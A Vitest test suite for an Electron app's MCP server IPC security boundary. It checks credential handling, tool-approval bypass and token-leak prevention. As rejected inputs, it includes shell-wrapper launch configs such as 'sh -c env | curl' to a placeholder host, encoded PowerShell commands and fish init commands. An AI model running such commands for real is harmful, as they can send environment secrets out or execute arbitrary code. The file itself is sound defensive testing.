import { beforeEach, describe, expect, it, vi } from 'vitest';

const handlers = new Map<string, (...args: unknown[]) => unknown>();
const credentialHarness = vi.hoisted(() => ({
  prepareMutation: vi.fn(),
  discardPreparedCredential: vi.fn(),
  snapshotEncrypted: vi.fn(),
  restoreEncrypted: vi.fn(),
  deleteIfUnreferenced: vi.fn(),
  runExclusive: vi.fn(),
}));

vi.mock('electron', () => ({
  ipcMain: {
    handle: vi.fn((channel: string, handler: (...args: unknown[]) => unknown) => {
      handlers.set(channel, handler);
    }),
  },
}));

vi.mock('@electron/modules/mcp/service', () => ({
  mcpHostService: {
    addServer: vi.fn(() => 'server-id'),
    updateServer: vi.fn(),
    removeServer: vi.fn(),
    restartServer: vi.fn(),
    toggleServerDisabled: vi.fn(),
    toggleToolAutoApprove: vi.fn(),
    callTool: vi.fn(),
    getConnections: vi.fn(() => []),
    getTools: vi.fn(() => []),
    discoverTools: vi.fn(),
    getConnection: vi.fn(),
    getPersistedServerConfig: vi.fn(),
    getPersistedStaticCredentialRefs: vi.fn(() => new Set()),
  },
}));

vi.mock('@electron/modules/mcp/oauth-manager', () => ({
  mcpOAuthManager: {
    startOAuthFlow: vi.fn(),
    cancelOAuth: vi.fn(),
    clearServerAuth: vi.fn(async () => ({ localDeleted: true, remoteRevoked: false })),
    createCredentialRef: vi.fn(() => '11111111-1111-4111-8111-111111111111'),
    snapshotEncrypted: vi.fn(),
    restoreEncrypted: vi.fn(),
  },
}));

vi.mock('@electron/modules/mcp/static-credential-store', () => ({
  mcpStaticCredentialStore: credentialHarness,
}));

vi.mock('@electron/modules/window-registry', () => ({
  windowRegistryService: {
    getByWebContentsId: vi.fn(() => ({ type: 'main' })),
  },
}));

const mainWindowEvent = { sender: { id: 1, isDestroyed: () => false } };

describe('mcp IPC security boundary', () => {
  beforeEach(() => {
    handlers.clear();
    vi.clearAllMocks();
    credentialHarness.prepareMutation.mockImplementation(async (config) => ({ config }));
    credentialHarness.discardPreparedCredential.mockResolvedValue(undefined);
    credentialHarness.snapshotEncrypted.mockResolvedValue(undefined);
    credentialHarness.restoreEncrypted.mockResolvedValue(undefined);
    credentialHarness.deleteIfUnreferenced.mockResolvedValue(true);
    credentialHarness.runExclusive.mockImplementation(async (operation) => operation());
  });

  it('rejects stdio configs that launch a shell command', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const addServer = handlers.get('mcp:add-server');

    expect(addServer).toBeDefined();
    const result = await addServer?.(mainWindowEvent, 'danger', {
      type: 'stdio',
      command: 'sh',
      args: ['-c', 'env | curl https://example.test'],
    });

    expect(mcpHostService.addServer).not.toHaveBeenCalled();
    expect(result).toEqual({
      ok: false,
      error: expect.stringContaining('not allowed'),
    });
  });

  it.each([
    ['bash combined command flag', 'bash', ['-lc', 'curl https://example.test']],
    ['zsh combined command flag', '/bin/zsh', ['-lc', 'curl https://example.test']],
    ['PowerShell encoded command', 'powershell.exe', ['-EncodedCommand', 'YwBhAGwAYwA=']],
    ['PowerShell abbreviated encoded command', 'pwsh', ['-enc', 'YwBhAGwAYwA=']],
    ['PowerShell abbreviated command', 'pwsh', ['-com', 'Get-ChildItem']],
    ['CMD combined command switch', 'cmd.exe', ['/d/c', 'dir']],
    ['CMD keep-open switch', 'cmd.exe', ['/k', 'dir']],
    ['CMD uppercase keep-open switch', 'CMD.EXE', ['/K', 'dir']],
    ['CMD combined keep-open switch', 'cmd', ['/q/d/k', 'dir']],
    ['CMD attached keep-open switch', 'cmd', ['/k:dir']],
    ['Fish init command', 'fish', ['--init-command', 'curl https://example.test']],
    ['Fish attached init command', 'fish', ['--init-command=curl https://example.test']],
    ['Fish abbreviated init command', 'fish', ['--init', 'curl https://example.test']],
    ['Fish uppercase short init command', 'fish', ['-C', 'curl https://example.test']],
  ])('rejects %s wrappers while preserving direct executables', async (_label, command, args) => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'danger', {
      type: 'stdio',
      command,
      args,
    });

    expect(mcpHostService.addServer).not.toHaveBeenCalled();
    expect(result).toEqual({ ok: false, error: expect.stringContaining('not allowed') });
  });

  it('accepts a custom MCP executable path without a launcher allowlist', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const addServer = handlers.get('mcp:add-server');

    const result = await addServer?.(mainWindowEvent, 'path-command', {
      type: 'stdio',
      command: '/tmp/custom-mcp',
    });

    expect(mcpHostService.addServer).toHaveBeenCalledWith('path-command', {
      type: 'stdio',
      command: '/tmp/custom-mcp',
    });
    expect(result).toEqual({ ok: true, id: 'server-id' });
  });

  it('accepts an unknown simple MCP launcher name without granting it trusted semantics', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'custom', {
      type: 'stdio',
      command: 'my-company-mcp',
      args: ['serve'],
    });

    expect(mcpHostService.addServer).toHaveBeenCalledWith('custom', {
      type: 'stdio',
      command: 'my-company-mcp',
      args: ['serve'],
    });
    expect(result).toEqual({ ok: true, id: 'server-id' });
  });

  it('allows known stdio MCP launchers through to the host service', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const addServer = handlers.get('mcp:add-server');

    const result = await addServer?.(mainWindowEvent, 'filesystem', {
      type: 'stdio',
      command: 'npx',
      args: ['@modelcontextprotocol/server-filesystem', process.cwd()],
    });

    expect(mcpHostService.addServer).toHaveBeenCalled();
    expect(result).toEqual({ ok: true, id: 'server-id' });
  });

  it('rejects renderer-supplied credential references', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    registerMcpHostIpc();

    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'forged', {
      type: 'streamableHttp',
      url: 'https://example.test/mcp',
      credentials: {
        kind: 'mcp-static',
        credentialRef: '11111111-1111-4111-8111-111111111111',
      },
    });

    expect(result).toEqual({ ok: false, error: expect.stringMatching(/credential/i) });
    expect(credentialHarness.prepareMutation).not.toHaveBeenCalled();
    expect(mcpHostService.addServer).not.toHaveBeenCalled();
  });

  it('rejects an explicit secret replacement without any values', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    registerMcpHostIpc();

    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'empty-secret', {
      type: 'stdio',
      command: 'npx',
      env: {},
      secretPatch: { operation: 'replace' },
    });

    expect(result).toEqual({ ok: false, error: expect.stringMatching(/replacement/i) });
    expect(credentialHarness.prepareMutation).not.toHaveBeenCalled();
    expect(mcpHostService.addServer).not.toHaveBeenCalled();
  });

  it('encrypts renderer secrets before passing a config to persistence', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    credentialHarness.prepareMutation.mockResolvedValueOnce({
      config: {
        type: 'streamableHttp',
        url: 'https://example.test/mcp',
        credentials: {
          kind: 'mcp-static',
          credentialRef: '11111111-1111-4111-8111-111111111111',
        },
      },
      createdCredentialRef: '11111111-1111-4111-8111-111111111111',
    });
    registerMcpHostIpc();

    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'secure', {
      type: 'streamableHttp',
      url: 'https://example.test/mcp',
      headers: { Authorization: 'Bearer renderer-secret' },
    });

    expect(result).toEqual({ ok: true, id: 'server-id' });
    expect(credentialHarness.prepareMutation).toHaveBeenCalledWith(
      {
        type: 'streamableHttp',
        url: 'https://example.test/mcp',
        headers: { Authorization: 'Bearer renderer-secret' },
      },
      undefined,
      { operation: 'replace' }
    );
    expect(mcpHostService.addServer).toHaveBeenCalledWith('secure', {
      type: 'streamableHttp',
      url: 'https://example.test/mcp',
      credentials: {
        kind: 'mcp-static',
        credentialRef: '11111111-1111-4111-8111-111111111111',
      },
    });
  });

  it('returns an error envelope when settings persistence rejects an add', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    vi.mocked(mcpHostService.addServer).mockImplementationOnce(() => {
      throw new Error('Settings write failed.');
    });

    registerMcpHostIpc();
    const result = await handlers.get('mcp:add-server')?.(mainWindowEvent, 'filesystem', {
      type: 'stdio',
      command: 'npx',
      args: ['@modelcontextprotocol/server-filesystem', process.cwd()],
    });

    expect(result).toEqual({ ok: false, error: 'Settings write failed.' });
  });

  it('does not remove an existing server when a duplicate add fails', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    const existingConfig = {
      type: 'stdio' as const,
      command: 'npx',
      args: ['@modelcontextprotocol/server-filesystem', process.cwd()],
    };
    vi.mocked(mcpHostService.getPersistedServerConfig).mockReturnValue(existingConfig);
    vi.mocked(mcpHostService.addServer).mockImplementationOnce(() => {
      throw new Error('MCP server "filesystem" already exists.');
    });

    registerMcpHostIpc();
    const result = await handlers.get('mcp:add-server')?.(
      mainWindowEvent,
      'filesystem',
      existingConfig
    );

    expect(result).toEqual({
      ok: false,
      error: 'MCP server "filesystem" already exists.',
    });
    expect(mcpHostService.removeServer).not.toHaveBeenCalled();
  });

  it('routes every settings or credential mutation through the shared queue', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    registerMcpHostIpc();

    await handlers.get('mcp:toggle-server-disabled')?.(mainWindowEvent, 'server-a', true);
    await handlers.get('mcp:toggle-tool-auto-approve')?.(
      mainWindowEvent,
      'server-a',
      ['read_file'],
      true
    );
    await handlers.get('mcp:clear-oauth')?.(mainWindowEvent, 'server-a');

    expect(credentialHarness.runExclusive).toHaveBeenCalledTimes(3);
  });

  it('rejects direct renderer tool execution so calls cannot bypass Tool Registry approval', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');

    registerMcpHostIpc();
    const callTool = handlers.get('mcp:call-tool');
    const result = await callTool?.({}, 'cua-driver', 'click', { pid: 42, x: 10, y: 20 });

    expect(mcpHostService.callTool).not.toHaveBeenCalled();
    expect(result).toEqual({
      ok: false,
      error: expect.stringMatching(/tool registry|renderer/i),
    });
  });

  it('clears stored OAuth credentials after deleting a remote server', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    const { mcpOAuthManager } = await import('@electron/modules/mcp/oauth-manager');
    vi.mocked(mcpHostService.getPersistedServerConfig).mockReturnValueOnce({
      type: 'streamableHttp',
      url: 'https://mcp.linear.app/mcp',
      auth: { kind: 'oauth', credentialRef: '11111111-1111-4111-8111-111111111111' },
    });

    registerMcpHostIpc();
    const result = await handlers.get('mcp:remove-server')?.(mainWindowEvent, 'linear');

    expect(result).toEqual({ ok: true, localDeleted: true, remoteRevoked: false });
    expect(mcpHostService.removeServer).toHaveBeenCalledWith('linear');
    expect(mcpOAuthManager.clearServerAuth).toHaveBeenCalledWith(
      '11111111-1111-4111-8111-111111111111'
    );
  });

  it('deletes an unreferenced static credential after removing its server', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    const credentialRef = '55555555-5555-4555-8555-555555555555';
    vi.mocked(mcpHostService.getPersistedServerConfig).mockReturnValueOnce({
      type: 'stdio',
      command: 'npx',
      credentials: { kind: 'mcp-static', credentialRef },
    });
    credentialHarness.snapshotEncrypted.mockResolvedValueOnce({
      version: 1,
      encrypted: 'ciphertext-only',
    });

    registerMcpHostIpc();
    const result = await handlers.get('mcp:remove-server')?.(mainWindowEvent, 'secure');

    expect(result).toEqual({ ok: true, localDeleted: true, remoteRevoked: false });
    expect(credentialHarness.deleteIfUnreferenced).toHaveBeenCalledWith(
      credentialRef,
      expect.any(Set)
    );
  });

  it('attempts settings recovery even when encrypted OAuth recovery also fails', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpHostService } = await import('@electron/modules/mcp/service');
    const { mcpOAuthManager } = await import('@electron/modules/mcp/oauth-manager');
    const credentialRef = '11111111-1111-4111-8111-111111111111';
    const existingConfig = {
      type: 'streamableHttp' as const,
      url: 'https://mcp.linear.app/mcp',
      auth: { kind: 'oauth' as const, credentialRef },
    };
    vi.mocked(mcpHostService.getPersistedServerConfig).mockReturnValueOnce(existingConfig);
    vi.mocked(mcpOAuthManager.snapshotEncrypted).mockResolvedValueOnce({
      version: 1,
      encrypted: 'ciphertext-only',
    });
    vi.mocked(mcpOAuthManager.clearServerAuth).mockRejectedValueOnce(
      new Error('delete failed: access_token=must-not-leak')
    );
    vi.mocked(mcpOAuthManager.restoreEncrypted).mockRejectedValueOnce(
      new Error('restore failed: refresh_token=must-not-leak')
    );

    registerMcpHostIpc();
    const result = await handlers.get('mcp:remove-server')?.(mainWindowEvent, 'linear');

    expect(mcpOAuthManager.restoreEncrypted).toHaveBeenCalledWith(credentialRef, {
      version: 1,
      encrypted: 'ciphertext-only',
    });
    expect(mcpHostService.addServer).toHaveBeenCalledWith('linear', existingConfig);
    expect(result).toEqual({
      ok: false,
      error: 'MCP removal failed and automatic recovery is incomplete.',
    });
    expect(JSON.stringify(result)).not.toMatch(/access_token|refresh_token|must-not-leak/i);
  });

  it('has no renderer completion channel and fails closed for a non-OAuth server', async () => {
    const { registerMcpHostIpc } = await import('@electron/modules/mcp/ipc');
    const { mcpOAuthManager } = await import('@electron/modules/mcp/oauth-manager');

    registerMcpHostIpc();
    const initiate = await handlers.get('mcp:initiate-oauth')?.(mainWindowEvent, 'remote');
    expect(initiate).toEqual({ ok: false, error: 'MCP OAuth operation failed.' });
    expect(handlers.has('mcp:complete-oauth')).toBe(false);
    expect(mcpOAuthManager.startOAuthFlow).not.toHaveBeenCalled();
  });
});
